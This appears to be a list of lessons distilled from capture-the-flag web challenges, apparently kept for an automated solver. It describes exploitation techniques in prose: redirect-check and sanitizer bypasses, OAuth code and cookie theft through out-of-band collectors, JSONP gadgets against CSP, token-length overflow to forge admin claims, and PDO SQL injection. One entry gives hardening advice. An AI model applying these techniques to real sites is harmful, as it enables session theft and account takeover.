- When a browser-side return_to check validates only the first slash-delimited segment with an anchored trusted-suffix regex, try `http:<RECEIVER>?@.<SUFFIX>` on an HTTPS page: `?` ends the host so the query satisfies the suffix, and the different scheme makes WHATWG resolve it as absolute rather than a same-scheme relative path; a host-root wildcard OOB receiver captures any appended code. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-25-return-to-suffix-regex-bypass-leaks-bearer-exchange-code---return_to-suffix-regex-bypass-leaks-bearer-exchange-code)
- Have the victim open a prompt=none authorize URL with attacker state; if the client rejects state but forwards the code into an error page that renders attacker HTML and keeps a referrerpolicy=unsafe-url element, an OOB request leaks the full URL and code via Referer for redemption. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-25-oauth-code-leak-from-state-htmli-with-unsafe-url-referrer---oauth-code-leak-from-state-htmli-with-unsafe-url-referrer)
- With an allowlist HTML sanitizer permitting body plus a window event attribute, a nested body start tag merges the attribute onto the real body; when the event has no in-page trigger (for example hashchange), open the page in a popup and navigate the popup to the same URL with a new fragment, then exfil document.cookie by registering a known account and posting the cookie into its public profile bio. Prerequisites: raw sanitized output, the tag and attribute allowed, popups permitted, and public profiles updated from an unauthenticated registration flow. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-25-xss-npm-body-onhashchange-allowlist-bypass-with-popup-fragme---xss-npm-body-onhashchange-allowlist-bypass-with-popup-fragment)
- If a reverse proxy keeps answering 502/503/504 after a backend restart, it may be waiting on its periodic Alive probe (Pound defaults to 30 s and needs dynamic backends compiled in); retry with sleeps past that interval and set client timeouts above single-threaded backend accept timeouts. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-25-pound-dead-backend-timer-needs-dynamic-backends-and-client-r---pound-dead-backend-timer-needs-dynamic-backends-and-client-retries)
- When HTML injection can place a script tag and CSP script-src allows only 'self', fuzz a same-origin JSON API that ignores callback= alone for a format switch such as format=jsonp; a callback-required error plus raw callback reflection in a text/javascript response confirms a JSONP script gadget. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-25-hidden-jsonp-mode-on-a-same-origin-api-under-script-src-self---hidden-jsonp-mode-on-a-same-origin-api-under-script-src-self)
- In a Go gateway in front of Rails, test a missing return after an auth error with malformed Basic credentials (no colon gives a nil Rails password that equals a nil Redis lookup); upload JSON via a multipart field so JSON.load_file reads it through to_path, and reach a MySQL client class with local_infile and init_command so a rogue server reads /proc/<pid>/environ of the process holding the flag. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-25-gateway-missing-return-plus-nil-basic-password-reaches-const---gateway-missing-return-plus-nil-basic-password-reaches-constantize-mysql-read)
- When a JSON API honors format extensions, request its .html shape: a text/html JSON body with unescaped stored fields is a stored-XSS sink for reviewer bots; if the reporting bot may close quickly, start an immediate keepalive fetch with credentials omitted to write document.cookie into the attacker's own token-authenticated profile. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-27-json-html-format-xss-and-keepalive-reviewer-cookie-writeback---json-html-format-xss-and-keepalive-reviewer-cookie-writeback)
- When a signed token serializer writes a string length as a narrow integer such as uint16 while the request validator accepts unbounded strings, send an overflowing-length string so the token decodes as a chosen short prefix plus attacker bytes for the next serialized fields (expiry, role/flags), then check whether trailing bytes are ignored. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-27-go-uint16-session-length-overflow-forges-admin-claims---go-uint16-session-length-overflow-forges-admin-claims)
- When a JS checker picks expected characters from a pool via splice, return arrays of one shared sentinel object from split (identity comparisons pass while side effects run) and wrap Array.prototype.splice to record chosen indices; replay them through the decoded pool to recover the exact password. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-28-js-safe-sentinel-split-patch-and-splice-index-replay---js-safe-sentinel-split-patch-and-splice-index-replay)
- When a client sanitiser queues denied tags without scrubbing their attributes and later removes them in a try/catch el.remove() loop, clobber a denied form's remove with a named child (<input id=remove>) so the form survives with its handler attributes and autofocus tabindex=0 fires onfocus on mount; prerequisites: a swallowed catch and mounting into the live DOM. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-28-sanitizer-drop-loop-remove-clobber-and-autofocus-form-handle---sanitizer-drop-loop-remove-clobber-and-autofocus-form-handler)
- When a bot needs an account-less OOB collector, skip ntfy.sh (browser publishing is rejected) and anonymous webhook.site (token creation is IP-limited); use a local collector behind a Cloudflare quick tunnel that returns a tiny image/gif with permissive CORS, and send the data over Image GET, no-cors fetch, sendBeacon and iframe at once. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-28-oob-collector-ntfy-blocked-and-quick-tunnel-image-gif---oob-collector-ntfy-blocked-and-quick-tunnel-image-gif)
- In PDO MySQL emulated prepares, a raw NUL can end a backtick identifier early and expose a bind placeholder while a trailing comment hides the real one; close the driver's quote with a raw quote from another parameter and use COALESCE(NULL,0x<hex>,'<junk>') AS '''' to return a chosen value under a quoted column name. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-28-pdo-emulated-prepare-nul-backtick-break-and-coalesce-alias---pdo-emulated-prepare-nul-backtick-break-and-coalesce-alias)
- When hardening or reviewing a client-side sanitiser that walks and removes untrusted nodes, cache Element.prototype accessors at module load and call them with Function.prototype.call (e.g. Element.prototype.remove.call(el)) instead of reading methods off the element, because named children or clobbered ids can shadow instance properties such as form.remove. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-28-sanitizer-clobber-hardening-and-css-animation-handler-trigge---sanitizer-clobber-hardening-and-css-animation-handler-trigger)
- When a SPA exposes its source map, diff exported API constants against client imports to locate hidden endpoints, and test url() values in role-gated CSS rules as privileged asset routes using any leaked role token. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-28-source-map-unused-endpoint-leaks-admin-token-and-css-asset---source-map-unused-endpoint-leaks-admin-token-and-css-asset)
- When filtering a catch-all SPA by response body size, calibrate the fallback with the same client and fuzzer you will use, because CDNs can inject client-specific scripts such as analytics beacons into HTML responses. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-28-go-fuzzers-see-cdn-injected-beacon-on-spa-fallbacks---go-fuzzers-see-cdn-injected-beacon-on-spa-fallbacks)
- For hash-derived SCF preview vaults, congest the shim reply with a huge cached=false body and stale load events to leak the salt, recover V8 xorshift128 Math.random via GF(2) across unknown base36 chunk boundaries to predict a 50-character salt, plant a cached file id matching it, and trigger the flag render during a fresh Bootstrap modal transition while a cycling document reinstalls onmessage and exfiltrates with keepalive fetch. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-28-chrome-postviewer-salt-leak-and-v8-math-random-final-race---chrome-postviewer-salt-leak-and-v8-mathrandom-final-race)
